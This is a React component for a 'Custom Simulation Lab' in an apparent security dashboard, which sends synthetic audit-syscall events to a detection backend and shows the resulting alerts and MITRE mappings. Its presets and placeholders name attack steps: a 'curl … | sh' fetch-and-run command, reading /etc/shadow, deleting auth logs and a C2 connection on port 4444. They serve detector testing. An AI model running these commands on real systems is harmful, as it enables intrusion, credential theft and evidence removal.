"use client";

import {
  AlertTriangle,
  CheckCircle2,
  FlaskConical,
  ListPlus,
  Loader2,
  Play,
  Plus,
  RefreshCw,
  Trash2,
} from "lucide-react";
import { useCallback, useEffect, useMemo, useState } from "react";

import { MitreIdButton } from "@/components/mitre/MitreContext";
import { Badge } from "@/components/ui/Badge";
import { Button } from "@/components/ui/Button";
import { api } from "@/lib/api";
import type {
  CustomEventResponse,
  CustomOptions,
  CustomStepSpec,
} from "@/lib/api";
import { formatScore } from "@/lib/format";
import { cx } from "@/lib/utils";

const INPUT_CLASS =
  "w-full rounded-xl border border-slate-200 bg-white/90 px-3 py-2 text-xs font-medium text-gray-800 shadow-sm outline-none transition-colors focus:border-indigo-400 focus:ring-2 focus:ring-indigo-500/20 dark:border-white/10 dark:bg-gray-950/80 dark:text-gray-100";

const LABEL_CLASS =
  "mb-1 block text-[10px] font-semibold uppercase tracking-wider text-gray-500 dark:text-gray-400";

interface QueueItem {
  id: string;
  spec: CustomStepSpec;
  label: string;
}

interface RunOutcome {
  alerted: boolean;
  title: string;
  detail: string;
  technique?: string;
  techniqueName?: string;
  severity?: string;
  risk?: number;
  score?: number;
}

function describeOutcome(res: CustomEventResponse): RunOutcome {
  const r = res.result;
  const alert = r.alert;
  const enrichment = r.enrichment;
  const severity = r.risk?.severity || alert?.severity;
  const riskScore = r.risk?.risk_score ?? alert?.risk_score;
  const ensemble = Number(
    (r.detection?.ensemble as number | undefined) ?? alert?.ensemble_score ?? 0,
  );
  const technique = enrichment?.primary_technique || alert?.primary_technique || "UNKNOWN";
  const techniqueName =
    enrichment?.primary_technique_name || alert?.primary_technique_name || "Unmapped Activity";
  if (r.alerted) {
    return {
      alerted: true,
      title: `Alert raised${severity ? ` · ${severity}` : ""}`,
      detail: `${technique} — ${techniqueName}${typeof riskScore === "number" ? ` · risk ${riskScore}/100` : ""}`,
      technique,
      techniqueName,
      severity,
      risk: riskScore,
      score: ensemble,
    };
  }
  return {
    alerted: false,
    title: "Clean event · no alert",
    detail: `AI-SOAR analyzed the event with no alert${Number.isFinite(ensemble) && ensemble > 0 ? ` · score ${formatScore(ensemble)}` : ""}.`,
    technique,
    techniqueName,
    score: ensemble,
  };
}

export default function CustomSimulation({
  onUpdated,
}: {
  onUpdated?: () => void | Promise<void>;
}) {
  const [options, setOptions] = useState<CustomOptions | null>(null);
  const [optionsError, setOptionsError] = useState<string | null>(null);
  const [loadingOptions, setLoadingOptions] = useState(true);

  const [programMode, setProgramMode] = useState<"existing" | "new">("new");
  const [program, setProgram] = useState("bash");
  const [actionId, setActionId] = useState("connect");
  const [host, setHost] = useState("");
  const [sourceIp, setSourceIp] = useState("");
  const [targetIp, setTargetIp] = useState("");
  const [port, setPort] = useState("4444");
  const [path, setPath] = useState("");
  const [argv, setArgv] = useState("");
  const [cap, setCap] = useState("CAP_SYS_ADMIN");
  const [modeBits, setModeBits] = useState("0755");
  const [uid, setUid] = useState<"auto" | "root" | "user">("auto");
  const [returnValue, setReturnValue] = useState("");

  const [queue, setQueue] = useState<QueueItem[]>([]);
  const [busy, setBusy] = useState<"single" | "queue" | null>(null);
  const [error, setError] = useState<string | null>(null);
  const [outcome, setOutcome] = useState<RunOutcome | null>(null);

  const loadOptions = useCallback(async () => {
    try {
      const opts = await api.customOptions();
      setOptions(opts);
      setOptionsError(null);
      setHost((prev) => prev || opts.defaults.host);
      setSourceIp((prev) => prev || opts.defaults.source_ip);
      setTargetIp((prev) => prev || opts.defaults.target_ip);
      setPort((prev) => prev || String(opts.defaults.port));
      setProgram((prev) => {
        if (opts.programs.some((p) => p.name === prev)) return prev;
        const fallback =
          opts.programs.find((p) => p.name === "bash")?.name ||
          opts.programs.find((p) => p.existing)?.name ||
          opts.programs[0]?.name ||
          "bash";
        return fallback;
      });
      setActionId((prev) =>
        opts.actions.some((a) => a.id === prev) ? prev : (opts.actions[0]?.id ?? "connect"),
      );
    } catch (e) {
      setOptionsError(e instanceof Error ? e.message : "Could not load simulation options.");
    } finally {
      setLoadingOptions(false);
    }
  }, []);

  useEffect(() => {
    loadOptions();
  }, [loadOptions]);

  const actions = options?.actions || [];
  const action = useMemo(
    () => actions.find((a) => a.id === actionId) || actions[0] || null,
    [actions, actionId],
  );
  const existingPrograms = useMemo(
    () => (options?.programs || []).filter((p) => p.existing),
    [options],
  );
  const programMenu = useMemo(() => {
    if (!options) return [];
    if (programMode === "existing") return existingPrograms;
    return options.programs;
  }, [options, programMode, existingPrograms]);

  function chooseAction(nextId: string) {
    setActionId(nextId);
    const next = actions.find((a) => a.id === nextId);
    if (next) {
      setPath(next.default_path || "");
      setReturnValue("");
      if (next.id === "connect") {
        setTargetIp((prev) => prev || options?.defaults.target_ip || "");
        setPort((prev) => prev || String(options?.defaults.port || 4444));
      }
    }
  }

  function chooseProgramMode(nextMode: "existing" | "new") {
    setProgramMode(nextMode);
    if (nextMode === "existing") {
      if (existingPrograms.length) {
        if (!existingPrograms.some((p) => p.name === program)) {
          setProgram(existingPrograms[0].name);
        }
      }
    } else if (options) {
      if (!options.programs.some((p) => p.name === program)) {
        setProgram(options.programs.find((p) => p.name === "bash")?.name || options.programs[0]?.name || "bash");
      }
    }
  }

  function buildSpec(): CustomStepSpec {
    const spec: CustomStepSpec = {
      program,
      action: actionId,
      host: host || options?.defaults.host,
      source_ip: sourceIp || options?.defaults.source_ip,
      uid,
    };
    if (returnValue.trim() !== "") spec.return_value = returnValue.trim();
    if (actionId === "connect") {
      spec.target_ip = targetIp.trim();
      spec.port = Number(port);
    }
    if (["openat", "execve", "chmod", "unlinkat"].includes(actionId)) {
      spec.path = path.trim();
    }
    if (actionId === "execve" && argv.trim()) spec.argv = argv.trim();
    if (actionId === "cap_capable") spec.cap = cap.trim();
    if (actionId === "chmod") spec.mode = modeBits.trim();
    return spec;
  }

  function stepLabel(spec: CustomStepSpec): string {
    const act = actions.find((a) => a.id === spec.action);
    const name = act?.event_name || spec.action;
    if (spec.action === "connect") return `${spec.program} · ${name} → ${spec.target_ip}:${spec.port}`;
    if (spec.path) return `${spec.program} · ${name} → ${spec.path}`;
    return `${spec.program} · ${name}`;
  }

  function validateDraft(): string | null {
    if (!program) return "Choose a program from the menu.";
    if (!actionId) return "Choose an action.";
    if (!action) return "Simulation options are not loaded yet.";
    if (programMode === "existing" && !existingPrograms.some((p) => p.name === program)) {
      return "Pick an existing program, or switch to “New program”.";
    }
    if (actionId === "connect") {
      if (!targetIp.trim()) return "Enter a target IP address for the connection.";
      if (!/^\d{1,3}(\.\d{1,3}){3}$/.test(targetIp.trim())) {
        return "Target IP must look like 203.0.113.55.";
      }
      const n = Number(port);
      if (!Number.isInteger(n) || n < 1 || n > 65535) return "Port must be between 1 and 65535.";
    }
    return null;
  }

  async function runStep(spec: CustomStepSpec): Promise<RunOutcome> {
    const res = await api.customEvent(spec);
    const next = describeOutcome(res);
    setOutcome(next);
    return next;
  }

  async function handleRunSingle() {
    const problem = validateDraft();
    if (problem) {
      setError(problem);
      return;
    }
    setError(null);
    setBusy("single");
    try {
      await runStep(buildSpec());
      await onUpdated?.();
      await loadOptions();
    } catch (e) {
      setError(e instanceof Error ? e.message : "Custom step failed.");
    } finally {
      setBusy(null);
    }
  }

  function handleAddToQueue() {
    const problem = validateDraft();
    if (problem) {
      setError(problem);
      return;
    }
    setError(null);
    const spec = buildSpec();
    setQueue((prev) => [
      ...prev,
      { id: `${Date.now()}-${prev.length}`, spec, label: stepLabel(spec) },
    ]);
  }

  async function handleRunQueue() {
    if (!queue.length || busy) return;
    setError(null);
    setBusy("queue");
    let completed = 0;
    try {
      for (const item of queue) {
        await runStep(item.spec);
        completed += 1;
        await onUpdated?.();
        await new Promise<void>((resolve) => {
          window.setTimeout(resolve, 500);
        });
      }
      setQueue([]);
      await loadOptions();
    } catch (e) {
      setError(e instanceof Error ? e.message : "Queue stopped on an error.");
      setQueue((prev) => prev.slice(completed));
    } finally {
      setBusy(null);
    }
  }

  function applyPreset(preset: {
    program: string;
    action: string;
    targetIp?: string;
    port?: string;
    path?: string;
    argv?: string;
    uid?: "auto" | "root" | "user";
  }) {
    setError(null);
    const exists = existingPrograms.some((p) => p.name === preset.program);
    setProgramMode(exists ? "existing" : "new");
    setProgram(preset.program);
    setActionId(preset.action);
    setTargetIp(preset.targetIp ?? options?.defaults.target_ip ?? targetIp);
    setPort(preset.port ?? port);
    setPath(preset.path ?? "");
    setArgv(preset.argv ?? "");
    setUid(preset.uid ?? "auto");
    setReturnValue("");
    const act = actions.find((a) => a.id === preset.action);
    if (act?.id === "chmod") setModeBits("0755");
    if (act?.id === "cap_capable") setCap("CAP_SYS_ADMIN");
  }

  function resetFields() {
    setError(null);
    setProgramMode("new");
    setProgram(options?.programs.find((p) => p.name === "bash")?.name || "bash");
    setActionId("connect");
    setHost(options?.defaults.host || "");
    setSourceIp(options?.defaults.source_ip || "");
    setTargetIp(options?.defaults.target_ip || "");
    setPort(String(options?.defaults.port || 4444));
    setPath("");
    setArgv("");
    setCap("CAP_SYS_ADMIN");
    setModeBits("0755");
    setUid("auto");
    setReturnValue("");
  }

  const presets: Array<{
    label: string;
    program: string;
    action: string;
    targetIp?: string;
    port?: string;
    path?: string;
    uid?: "auto" | "root" | "user";
  }> = [
    { label: "New IP connection (curl → C2)", program: "curl", action: "connect", targetIp: "45.33.32.156", port: "4444", uid: "root" },
    { label: "Read credentials (cat → /etc/shadow)", program: "cat", action: "openat", path: "/etc/shadow", uid: "root" },
    { label: "Delete auth log (bash → unlinkat)", program: "bash", action: "unlinkat", path: "/var/log/auth.log", uid: "root" },
    { label: "Become root (bash → setuid 0)", program: "bash", action: "setuid", uid: "root" },
    { label: "Exec payload (bash → execve)", program: "bash", action: "execve", path: "/tmp/payload.sh", uid: "root" },
    { label: "Clean baseline (worker → fstat)", program: "worker", action: "fstat", uid: "user" },
  ];

  if (loadingOptions && !options) {
    return (
      <section
        id="custom-simulation"
        className="card-surface flex h-48 items-center justify-center p-6 text-xs text-gray-500 dark:text-gray-400"
      >
        <Loader2 className="mr-2 size-4 animate-spin text-indigo-500" />
        Loading custom simulation controls…
      </section>
    );
  }

  return (
    <section id="custom-simulation" className="card-surface relative overflow-hidden p-5 sm:p-6">
      <div className="gradient-bar absolute inset-x-0 top-0 h-1 opacity-80" />
      <div className="flex flex-col gap-4 lg:flex-row lg:items-start lg:justify-between">
        <div className="min-w-0">
          <div className="flex items-center gap-2 text-[11px] font-semibold uppercase tracking-wider text-indigo-600 dark:text-indigo-400">
            <span className="inline-flex size-6 items-center justify-center rounded-lg bg-gradient-to-br from-indigo-500 to-violet-600 text-white shadow-sm shadow-indigo-500/30">
              <FlaskConical className="size-3.5" />
            </span>
            Custom Simulation Lab
          </div>
          <p className="mt-2 max-w-3xl text-xs leading-relaxed text-gray-500 dark:text-gray-400">
            Build your own audit events and send them to the real AI-SOAR backend. Create a new IP
            connection with a new or existing program from the menu, queue several steps, and watch
            the detector, MITRE mapping and 3D map update.
          </p>
        </div>
        <div className="flex shrink-0 flex-wrap gap-2">
          <Button
            type="button"
            variant="secondary"
            className="h-8 px-2.5 text-[11px]"
            onClick={() => loadOptions()}
            disabled={!!busy}
          >
            <RefreshCw className={cx("mr-1.5 size-3.5", busy && "animate-spin")} />
            Refresh menus
          </Button>
          <Button
            type="button"
            variant="secondary"
            className="h-8 px-2.5 text-[11px]"
            onClick={resetFields}
            disabled={!!busy}
          >
            Reset fields
          </Button>
        </div>
      </div>

      {optionsError && (
        <p className="mt-4 inline-flex items-center gap-2 rounded-xl border border-amber-200 bg-amber-50 px-3 py-2 text-[11px] text-amber-700 dark:border-amber-500/30 dark:bg-amber-500/10 dark:text-amber-300">
          <AlertTriangle className="size-3.5 shrink-0" />
          {optionsError}
        </p>
      )}

      <div className="mt-5 grid grid-cols-1 gap-5 xl:grid-cols-[minmax(0,1.45fr)_minmax(280px,0.9fr)]">
        <div className="space-y-4">
          {/* Presets */}
          <div>
            <div className={LABEL_CLASS}>Quick presets</div>
            <div className="flex flex-wrap gap-1.5">
              {presets.map((p) => (
                <button
                  key={p.label}
                  type="button"
                  onClick={() => applyPreset(p)}
                  disabled={!!busy}
                  className="rounded-lg border border-indigo-200/80 bg-indigo-50/70 px-2.5 py-1.5 text-[10px] font-medium text-indigo-700 transition-colors hover:border-indigo-400 hover:bg-indigo-100 disabled:opacity-50 dark:border-indigo-400/25 dark:bg-indigo-500/10 dark:text-indigo-300 dark:hover:bg-indigo-500/20"
                >
                  {p.label}
                </button>
              ))}
            </div>
          </div>

          {/* Program and action */}
          <div className="grid grid-cols-1 gap-4 sm:grid-cols-2">
            <div>
              <div className={LABEL_CLASS}>Program</div>
              <div className="mb-2 inline-flex rounded-xl border border-slate-200 bg-slate-100/70 p-0.5 text-[10px] font-semibold dark:border-white/10 dark:bg-white/[0.04]">
                <button
                  type="button"
                  onClick={() => chooseProgramMode("new")}
                  className={cx(
                    "rounded-lg px-2.5 py-1.5 transition-colors",
                    programMode === "new"
                      ? "bg-white text-indigo-700 shadow-sm dark:bg-gray-800 dark:text-indigo-300"
                      : "text-gray-500 hover:text-gray-700 dark:text-gray-400 dark:hover:text-gray-200",
                  )}
                >
                  New program
                </button>
                <button
                  type="button"
                  onClick={() => chooseProgramMode("existing")}
                  className={cx(
                    "rounded-lg px-2.5 py-1.5 transition-colors",
                    programMode === "existing"
                      ? "bg-white text-indigo-700 shadow-sm dark:bg-gray-800 dark:text-indigo-300"
                      : "text-gray-500 hover:text-gray-700 dark:text-gray-400 dark:hover:text-gray-200",
                  )}
                >
                  Existing in session{existingPrograms.length ? ` (${existingPrograms.length})` : ""}
                </button>
              </div>
              <select
                aria-label="Program from the predefined menu"
                value={programMenu.some((p) => p.name === program) ? program : ""}
                onChange={(e) => setProgram(e.target.value)}
                disabled={!!busy || !programMenu.length}
                className={INPUT_CLASS}
              >
                {!programMenu.length && (
                  <option value="">
                    {programMode === "existing"
                      ? "No existing programs yet — start a scenario or use New program"
                      : "No programs available"}
                  </option>
                )}
                {programMenu.map((p) => (
                  <option key={`${programMode}-${p.name}`} value={p.name}>
                    {p.label}
                  </option>
                ))}
              </select>
              <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
                {programMode === "existing"
                  ? "Reuses a program already seen in this session."
                  : "Adds a new program to the 3D system map from the predefined menu."}
              </p>
            </div>

            <div>
              <label htmlFor="custom-action" className={LABEL_CLASS}>
                Action (audit syscall)
              </label>
              <select
                id="custom-action"
                value={action?.id || actionId}
                onChange={(e) => chooseAction(e.target.value)}
                disabled={!!busy || !actions.length}
                className={INPUT_CLASS}
              >
                {actions.map((a) => (
                  <option key={a.id} value={a.id}>
                    {a.label}
                  </option>
                ))}
              </select>
              {action && (
                <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
                  {action.description}
                </p>
              )}
            </div>
          </div>

          {/* Target details */}
          <div className="rounded-2xl border border-slate-200/80 bg-slate-50/60 p-4 dark:border-white/10 dark:bg-white/[0.02]">
            <div className="grid grid-cols-1 gap-4 sm:grid-cols-2">
              {actionId === "connect" && (
                <>
                  <div>
                    <label htmlFor="custom-target-ip" className={LABEL_CLASS}>
                      Target IP (new or existing external IP)
                    </label>
                    <input
                      id="custom-target-ip"
                      value={targetIp}
                      onChange={(e) => setTargetIp(e.target.value)}
                      placeholder="45.33.32.156"
                      list="custom-known-ips"
                      disabled={!!busy}
                      className={cx(INPUT_CLASS, "font-mono")}
                    />
                    <datalist id="custom-known-ips">
                      {(options?.known_ips || []).map((ip) => (
                        <option key={ip} value={ip} />
                      ))}
                    </datalist>
                    {(options?.known_ips || []).length > 0 && (
                      <div className="mt-1.5 flex flex-wrap gap-1">
                        {(options?.known_ips || []).slice(0, 6).map((ip) => (
                          <button
                            key={ip}
                            type="button"
                            onClick={() => setTargetIp(ip)}
                            disabled={!!busy}
                            title="Use this known IP"
                            className="rounded-md bg-white px-1.5 py-0.5 font-mono text-[10px] text-gray-600 ring-1 ring-slate-200 transition-colors hover:ring-indigo-400 dark:bg-white/5 dark:text-gray-300 dark:ring-white/10"
                          >
                            {ip}
                          </button>
                        ))}
                      </div>
                    )}
                    <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
                      Type any public IPv4 address (for example 45.33.32.156) to create a brand-new connection in the 3D map.
                    </p>
                  </div>
                  <div>
                    <label htmlFor="custom-port" className={LABEL_CLASS}>
                      Port
                    </label>
                    <input
                      id="custom-port"
                      type="number"
                      min={1}
                      max={65535}
                      value={port}
                      onChange={(e) => setPort(e.target.value)}
                      disabled={!!busy}
                      className={cx(INPUT_CLASS, "font-mono")}
                    />
                    <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
                      Example: 4444 for C2, 8443 for HTTPS, 22 for SSH.
                    </p>
                  </div>
                </>
              )}

              {["openat", "execve", "chmod", "unlinkat"].includes(actionId) && (
                <div className={actionId === "execve" && argv !== "" ? "" : "sm:col-span-2"}>
                  <label htmlFor="custom-path" className={LABEL_CLASS}>
                    File path
                  </label>
                  <input
                    id="custom-path"
                    value={path}
                    onChange={(e) => setPath(e.target.value)}
                    placeholder={action?.default_path || "/tmp/file"}
                    disabled={!!busy}
                    className={cx(INPUT_CLASS, "font-mono")}
                  />
                  <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
                    {actionId === "openat"
                      ? "Sensitive examples: /etc/shadow, /etc/passwd, /root/.ssh/id_rsa."
                      : actionId === "unlinkat"
                        ? "Examples: /var/log/auth.log, /var/log/syslog, /root/.bash_history."
                        : actionId === "chmod"
                          ? "Example: /tmp/payload.sh with mode 0755."
                          : "Example: /tmp/payload.sh or /usr/bin/curl."}
                  </p>
                </div>
              )}

              {actionId === "execve" && (
                <div>
                  <label htmlFor="custom-argv" className={LABEL_CLASS}>
                    Command arguments (optional)
                  </label>
                  <input
                    id="custom-argv"
                    value={argv}
                    onChange={(e) => setArgv(e.target.value)}
                    placeholder="curl http://203.0.113.55/p.sh | sh"
                    disabled={!!busy}
                    className={cx(INPUT_CLASS, "font-mono")}
                  />
                  <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
                    Added to the argv field for command and payload detection.
                  </p>
                </div>
              )}

              {actionId === "chmod" && (
                <div>
                  <label htmlFor="custom-mode" className={LABEL_CLASS}>
                    Permission mode
                  </label>
                  <input
                    id="custom-mode"
                    value={modeBits}
                    onChange={(e) => setModeBits(e.target.value)}
                    placeholder="0755"
                    disabled={!!busy}
                    className={cx(INPUT_CLASS, "font-mono")}
                  />
                </div>
              )}

              {actionId === "cap_capable" && (
                <div className="sm:col-span-2">
                  <label htmlFor="custom-cap" className={LABEL_CLASS}>
                    Capability
                  </label>
                  <input
                    id="custom-cap"
                    value={cap}
                    onChange={(e) => setCap(e.target.value)}
                    placeholder="CAP_SYS_ADMIN"
                    disabled={!!busy}
                    className={cx(INPUT_CLASS, "font-mono")}
                  />
                </div>
              )}

              <div>
                <label htmlFor="custom-host" className={LABEL_CLASS}>
                  Host
                </label>
                <select
                  id="custom-host"
                  value={host}
                  onChange={(e) => setHost(e.target.value)}
                  disabled={!!busy}
                  className={cx(INPUT_CLASS, "font-mono")}
                >
                  {(options?.hosts || []).map((h) => (
                    <option key={h} value={h}>
                      {h}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label htmlFor="custom-source-ip" className={LABEL_CLASS}>
                  Source IP
                </label>
                <input
                  id="custom-source-ip"
                  value={sourceIp}
                  onChange={(e) => setSourceIp(e.target.value)}
                  placeholder="10.100.1.26"
                  disabled={!!busy}
                  className={cx(INPUT_CLASS, "font-mono")}
                />
              </div>

              <div>
                <label htmlFor="custom-uid" className={LABEL_CLASS}>
                  Run as user
                </label>
                <select
                  id="custom-uid"
                  value={uid}
                  onChange={(e) => setUid(e.target.value as "auto" | "root" | "user")}
                  disabled={!!busy}
                  className={INPUT_CLASS}
                >
                  <option value="auto">Auto (action default)</option>
                  <option value="root">root (uid 0)</option>
                  <option value="user">normal user (uid 1000)</option>
                </select>
              </div>

              <div>
                <label htmlFor="custom-return" className={LABEL_CLASS}>
                  Syscall return value (optional)
                </label>
                <input
                  id="custom-return"
                  type="number"
                  value={returnValue}
                  onChange={(e) => setReturnValue(e.target.value)}
                  placeholder={action ? `Auto (${action.default_return})` : "Auto"}
                  disabled={!!busy}
                  className={cx(INPUT_CLASS, "font-mono")}
                />
              </div>
            </div>
          </div>

          {/* Run controls */}
          <div className="flex flex-wrap items-center gap-2.5">
            <Button
              type="button"
              className="h-9 px-3.5 text-xs"
              onClick={handleRunSingle}
              disabled={!!busy || !action}
            >
              {busy === "single" ? (
                <Loader2 className="mr-1.5 size-3.5 animate-spin" />
              ) : (
                <Play className="mr-1.5 size-3.5" />
              )}
              Run this step now
            </Button>
            <Button
              type="button"
              variant="secondary"
              className="h-9 px-3.5 text-xs"
              onClick={handleAddToQueue}
              disabled={!!busy || !action}
            >
              <ListPlus className="mr-1.5 size-3.5" />
              Add step to queue
            </Button>
            {error && (
              <p className="inline-flex items-center gap-1.5 text-[11px] font-medium text-red-600 dark:text-red-400">
                <AlertTriangle className="size-3.5 shrink-0" />
                {error}
              </p>
            )}
          </div>

          {outcome && (
            <div
              className={cx(
                "flex flex-wrap items-start gap-3 rounded-2xl border px-4 py-3",
                outcome.alerted
                  ? "border-rose-200 bg-rose-50/80 dark:border-rose-500/30 dark:bg-rose-500/10"
                  : "border-emerald-200 bg-emerald-50/80 dark:border-emerald-500/30 dark:bg-emerald-500/10",
              )}
            >
              {outcome.alerted ? (
                <AlertTriangle className="mt-0.5 size-4 shrink-0 text-rose-500 dark:text-rose-300" />
              ) : (
                <CheckCircle2 className="mt-0.5 size-4 shrink-0 text-emerald-500 dark:text-emerald-300" />
              )}
              <div className="min-w-0 flex-1">
                <div className="flex flex-wrap items-center gap-2">
                  <span className="text-xs font-semibold text-gray-900 dark:text-gray-50">
                    {outcome.title}
                  </span>
                  {outcome.severity && <Badge variant="error">{outcome.severity}</Badge>}
                  {typeof outcome.risk === "number" && (
                    <span className="font-mono text-[10px] text-gray-500 dark:text-gray-400">
                      risk {outcome.risk}/100
                    </span>
                  )}
                </div>
                <div className="mt-1.5 flex flex-wrap items-center gap-2 text-[11px] text-gray-600 dark:text-gray-300">
                  {outcome.technique && (
                    <MitreIdButton id={outcome.technique} name={outcome.techniqueName} />
                  )}
                  <span>{outcome.detail}</span>
                </div>
              </div>
            </div>
          )}
        </div>

        {/* Queue */}
        <div className="rounded-2xl border border-slate-200/80 bg-white/70 p-4 dark:border-white/10 dark:bg-white/[0.03]">
          <div className="flex items-center justify-between gap-2">
            <h3 className="inline-flex items-center gap-1.5 text-[11px] font-semibold uppercase tracking-wider text-gray-600 dark:text-gray-300">
              <Plus className="size-3.5 text-indigo-500 dark:text-indigo-300" />
              Step queue ({queue.length})
            </h3>
            <button
              type="button"
              onClick={() => setQueue([])}
              disabled={!queue.length || !!busy}
              className="inline-flex items-center gap-1 rounded-lg px-2 py-1 text-[10px] font-medium text-gray-500 transition-colors hover:bg-red-50 hover:text-red-600 disabled:opacity-40 dark:text-gray-400 dark:hover:bg-red-500/10 dark:hover:text-red-300"
            >
              <Trash2 className="size-3" />
              Clear
            </button>
          </div>
          <p className="mt-1.5 text-[10px] leading-relaxed text-gray-400 dark:text-gray-500">
            Add steps in any order, then run them one by one. Each step goes to the live backend.
          </p>
          {queue.length ? (
            <ol className="mt-3 space-y-1.5">
              {queue.map((item, i) => (
                <li
                  key={item.id}
                  className="flex items-center justify-between gap-2 rounded-xl border border-slate-200/80 bg-white/80 px-2.5 py-2 text-[10px] text-gray-700 dark:border-white/10 dark:bg-gray-950/50 dark:text-gray-200"
                >
                  <span className="min-w-0 break-all">
                    <span className="mr-1.5 font-mono font-bold text-indigo-600 dark:text-indigo-300">
                      {i + 1}.
                    </span>
                    <span className="font-mono">{item.label}</span>
                  </span>
                  <button
                    type="button"
                    onClick={() => setQueue((prev) => prev.filter((q) => q.id !== item.id))}
                    disabled={!!busy}
                    title="Remove step"
                    aria-label="Remove step"
                    className="shrink-0 rounded-md p-1 text-gray-400 transition-colors hover:bg-red-50 hover:text-red-600 disabled:opacity-40 dark:hover:bg-red-500/10 dark:hover:text-red-300"
                  >
                    <Trash2 className="size-3" />
                  </button>
                </li>
              ))}
            </ol>
          ) : (
            <div className="mt-3 rounded-xl border border-dashed border-slate-300/80 px-3 py-5 text-center text-[10px] leading-relaxed text-gray-400 dark:border-white/10 dark:text-gray-500">
              Queue is empty. Set the fields and click “Add step to queue”.
            </div>
          )}
          <div className="mt-3 flex flex-wrap gap-2">
            <Button
              type="button"
              className="h-8 flex-1 px-3 text-[11px]"
              onClick={handleRunQueue}
              disabled={!queue.length || !!busy}
            >
              {busy === "queue" ? (
                <Loader2 className="mr-1.5 size-3.5 animate-spin" />
              ) : (
                <Play className="mr-1.5 size-3.5" />
              )}
              {busy === "queue" ? "Running queue…" : `Run queue (${queue.length})`}
            </Button>
          </div>
        </div>
      </div>
    </section>
  );
}
